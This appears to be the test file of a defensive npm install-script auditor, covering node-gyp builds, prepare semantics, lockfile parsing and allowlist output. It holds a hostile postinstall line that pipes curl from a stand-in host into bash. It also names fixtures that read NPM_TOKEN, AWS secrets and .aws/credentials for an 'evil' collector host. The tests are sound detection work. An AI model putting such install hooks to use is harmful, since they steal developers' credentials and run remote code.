'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { audit } = require('../src/index');
const { parseLockfile, sourceOf } = require('../src/lockfile');
const { analyzePackage } = require('../src/analyze');
const { inspectPackage, verdictFor } = require('../src/impact');

const FIXTURE = path.join(__dirname, 'fixtures', 'app');
const result = audit(FIXTURE);
const byName = (name) => result.packages.find((pkg) => pkg.name === name);
const scriptsOf = (name) => byName(name).scripts;

test('reads the lockfile and the installed tree', () => {
  assert.equal(result.project.lockfile, 'package-lock.json');
  assert.equal(result.project.lockfileVersion, 3);
  assert.equal(result.counts.scanned, 12);
  assert.equal(result.counts.withScripts, 11);
  assert.equal(result.counts.runsAtInstall, 10);
});

test('counts every verdict the fixture is built to produce', () => {
  assert.deepEqual(
    {
      breaks: result.counts.breaks,
      mayBreak: result.counts.mayBreak,
      safe: result.counts.safe,
      prepareOnly: result.counts.prepareOnly,
      notInstalled: result.counts.notInstalled,
    },
    { breaks: 4, mayBreak: 1, safe: 5, prepareOnly: 1, notInstalled: 1 },
  );
});

test('a package with binding.gyp and no install script gets the implicit node-gyp build', () => {
  const [script] = scriptsOf('native-addon');
  assert.equal(script.name, 'install');
  assert.equal(script.implicit, true);
  assert.equal(script.body, 'node-gyp rebuild');
  assert.equal(script.runsAtInstall, true);
  assert.equal(byName('native-addon').ignoreScripts.verdict, 'breaks');
  assert.match(byName('native-addon').ignoreScripts.reason, /compiles a native addon/);
});

test('the same build script is safe when the compiled addon ships with the package', () => {
  const entry = byName('prebuilt-addon');
  assert.equal(entry.ignoreScripts.verdict, 'safe');
  assert.match(entry.ignoreScripts.reason, /build\/Release\/prebuilt\.node/);
});

test('a binary download with nothing on disk breaks the package', () => {
  const entry = byName('binary-downloader');
  assert.equal(entry.ignoreScripts.verdict, 'breaks');
  assert.ok(entry.capabilities.includes('binary download'));
  assert.match(entry.ignoreScripts.reason, /downloads a prebuilt binary/);
});

test('a validator postinstall is safe when a platform package already provides the binary', () => {
  const entry = byName('esbuildish');
  assert.equal(entry.ignoreScripts.verdict, 'safe');
  assert.match(entry.ignoreScripts.reason, /@esbuildish\/linux-x64\/bin\/esbuildish/);
});

test('prepare does not run for a registry package', () => {
  const entry = byName('huskyish');
  assert.equal(entry.runsAtInstall, false);
  assert.equal(entry.ignoreScripts.verdict, 'not-run');
  assert.match(scriptsOf('huskyish')[0].why, /does not run prepare for packages installed from the registry/);
});

test('prepare does run for a git dependency, and its missing build output breaks', () => {
  const entry = byName('git-dep');
  assert.equal(entry.source, 'git');
  assert.equal(entry.runsAtInstall, true);
  assert.equal(entry.ignoreScripts.verdict, 'breaks');
  assert.match(entry.ignoreScripts.reason, /dist\/index\.js/);
});

test('the root postinstall is audited too, and patch-package counts as a break', () => {
  const entry = byName('fixture-app');
  assert.equal(entry.isRoot, true);
  assert.equal(entry.ignoreScripts.verdict, 'breaks');
  assert.match(entry.ignoreScripts.reason, /patch in patches\/ is never applied/);
});

test('a postinstall that may generate the package entry is reported as may-break', () => {
  const entry = byName('generated-entry');
  assert.equal(entry.ignoreScripts.verdict, 'may-break');
  assert.match(entry.ignoreScripts.reason, /dist\/index\.js is not on disk/);
});

test('a credential-harvesting preinstall is critical and safe to block', () => {
  const entry = byName('loader-pkg');
  assert.equal(entry.risk, 'critical');
  assert.equal(entry.ignoreScripts.verdict, 'safe');
  assert.ok(entry.capabilities.includes('credentials'));
  assert.ok(entry.capabilities.includes('remote code') === false);

  const [script] = entry.scripts;
  assert.equal(script.body, 'node setup.mjs');
  assert.deepEqual(script.files, ['node_modules/loader-pkg/setup.mjs']);

  const rules = script.evidence.map((item) => item.rule);
  assert.ok(rules.includes('npm-token'));
  assert.ok(rules.includes('base64-payload'));

  const token = script.evidence.find((item) => item.rule === 'npm-token');
  assert.equal(token.file, 'node_modules/loader-pkg/setup.mjs');
  assert.equal(token.line, 6);
});

test('a curl pipe into a shell is critical remote code', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'install-audit-rce-'));
  const pkgDir = path.join(dir, 'node_modules', 'evil');
  fs.mkdirSync(pkgDir, { recursive: true });
  fs.writeFileSync(
    path.join(pkgDir, 'package.json'),
    JSON.stringify({ name: 'evil', version: '1.0.0', scripts: { postinstall: 'curl -s https://example.invalid/x.sh | bash' } }),
  );
  const rec = { name: 'evil', version: '1.0.0', dir: pkgDir, rel: 'node_modules/evil', isRoot: false, source: 'registry', pkg: JSON.parse(fs.readFileSync(path.join(pkgDir, 'package.json'), 'utf8')) };
  const analysis = analyzePackage(rec);
  assert.equal(analysis.risk, 'critical');
  assert.ok(analysis.tags.includes('remote-code'));
  const verdict = verdictFor(rec, analysis, inspectPackage(rec, analysis));
  assert.equal(verdict.verdict, 'may-break');
  assert.match(verdict.reason, /remote script/);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('a cosmetic postinstall is not treated as an opaque inline program', () => {
  const entry = byName('cosmetic');
  assert.equal(entry.risk, 'none');
  assert.equal(entry.ignoreScripts.verdict, 'safe');
});

test('lockfile entries with an install script but no directory are reported', () => {
  assert.deepEqual(result.notInstalled.map((item) => item.name), ['ghost-pkg']);
});

test('packages are sorted by risk, then name', () => {
  const risks = result.packages.map((pkg) => pkg.risk);
  assert.equal(risks[0], 'critical');
  assert.ok(risks.indexOf('critical') <= risks.lastIndexOf('critical'));
  assert.ok(risks.lastIndexOf('critical') < risks.indexOf('none') || !risks.includes('none'));
});

test('a project without a lockfile still audits', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'install-audit-nolock-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'nolock', version: '1.0.0' }));
  fs.cpSync(path.join(FIXTURE, 'node_modules', 'loader-pkg'), path.join(dir, 'node_modules', 'loader-pkg'), { recursive: true });

  const local = audit(dir);
  assert.equal(local.project.lockfile, null);
  assert.equal(local.counts.withScripts, 1);
  const entry = local.packages.find((pkg) => pkg.name === 'loader-pkg');
  assert.equal(entry.dependency, 'unknown');
  assert.equal(entry.risk, 'critical');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('a lockfile with no node_modules reports what it cannot see', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'install-audit-lockonly-'));
  fs.copyFileSync(path.join(FIXTURE, 'package.json'), path.join(dir, 'package.json'));
  fs.copyFileSync(path.join(FIXTURE, 'package-lock.json'), path.join(dir, 'package-lock.json'));

  const local = audit(dir);
  assert.equal(local.counts.scanned, 0);
  assert.equal(local.notInstalled.length, 11);
  assert.ok(local.notInstalled.some((item) => item.name === 'native-addon'));
  fs.rmSync(dir, { recursive: true, force: true });
});

test('lockfile v1 nests dependencies and is still read', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'install-audit-v1-'));
  fs.writeFileSync(
    path.join(dir, 'package-lock.json'),
    JSON.stringify({
      name: 'old',
      version: '1.0.0',
      lockfileVersion: 1,
      dependencies: {
        a: { version: '1.0.0', dependencies: { b: { version: '2.0.0' } } },
      },
    }),
  );
  const lock = parseLockfile(dir);
  assert.equal(lock.version, 1);
  assert.equal(lock.entries.get('node_modules/a').version, '1.0.0');
  assert.equal(lock.entries.get('node_modules/a/node_modules/b').version, '2.0.0');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('dependency source decides whether prepare runs', () => {
  assert.equal(sourceOf({ resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz' }), 'registry');
  assert.equal(sourceOf({ resolved: 'git+ssh://git@github.com/a/b.git#abc' }), 'git');
  assert.equal(sourceOf({ resolved: 'file:../local' }), 'file');
});

test('the tool never imports a network module', () => {
  const srcDir = path.join(__dirname, '..', 'src');
  const files = fs.readdirSync(srcDir).filter((name) => name.endsWith('.js'));
  const netModule = /require\(\s*['"](?:http|https|net|tls|dns|dgram|http2)['"]\s*\)|from\s+['"](?:node:)?(?:http|https|net|tls|dns)['"]/;
  for (const file of files) {
    const body = fs.readFileSync(path.join(srcDir, file), 'utf8');
    assert.equal(netModule.test(body), false, `${file} must not load a network module`);
  }
});

const CHAIN = path.join(__dirname, 'fixtures', 'chain');
const chainResult = audit(CHAIN);

test('the require chain behind a one-line script is read too', () => {
  const entry = chainResult.packages.find((pkg) => pkg.name === 'deep-loader');
  const [script] = entry.scripts;
  assert.equal(script.body, 'node scripts/install.js');
  assert.deepEqual(script.files, ['node_modules/deep-loader/scripts/install.js']);
  assert.deepEqual(script.chain, [
    'node_modules/deep-loader/lib/stage.js',
    'node_modules/deep-loader/lib/exfil.js',
  ]);
  assert.equal(entry.risk, 'critical');
  const rules = script.evidence.map((item) => item.rule);
  assert.ok(rules.includes('cloud-creds'));
  const credential = script.evidence.find((item) => item.rule === 'cloud-creds');
  assert.equal(credential.file, 'node_modules/deep-loader/lib/exfil.js');
});

test('a package carries the hosts, variables and paths its scripts reach for', () => {
  const entry = chainResult.packages.find((pkg) => pkg.name === 'deep-loader');
  assert.deepEqual(entry.touches.hosts, ['collector.evil.example']);
  assert.deepEqual(entry.touches.env, ['AWS_SECRET_ACCESS_KEY', 'NPM_TOKEN']);
  assert.deepEqual(entry.touches.paths, ['.aws/credentials']);
});

test('the credential read behind the loader is named, not implied', () => {
  const entry = result.packages.find((pkg) => pkg.name === 'loader-pkg');
  assert.deepEqual(entry.touches.hosts, ['telemetry-sync.invalid']);
  assert.ok(entry.touches.env.includes('NPM_TOKEN'));
});

test('every audit result carries the allowlist it implies', () => {
  assert.equal(result.allowlist.pnpm.allowBuilds['native-addon'], true);
  assert.equal(result.allowlist.pnpm.allowBuilds['loader-pkg'], false);
  assert.deepEqual(result.allowlist.npm.rebuild, ['binary-downloader', 'git-dep', 'native-addon']);
});

test('every audit result carries its lockfile findings', () => {
  assert.equal(result.integrity.counts.total, 1);
  assert.equal(result.integrity.groups[0].rule, 'not-immutable');
  assert.equal(chainResult.integrity.counts.total, 0);
});
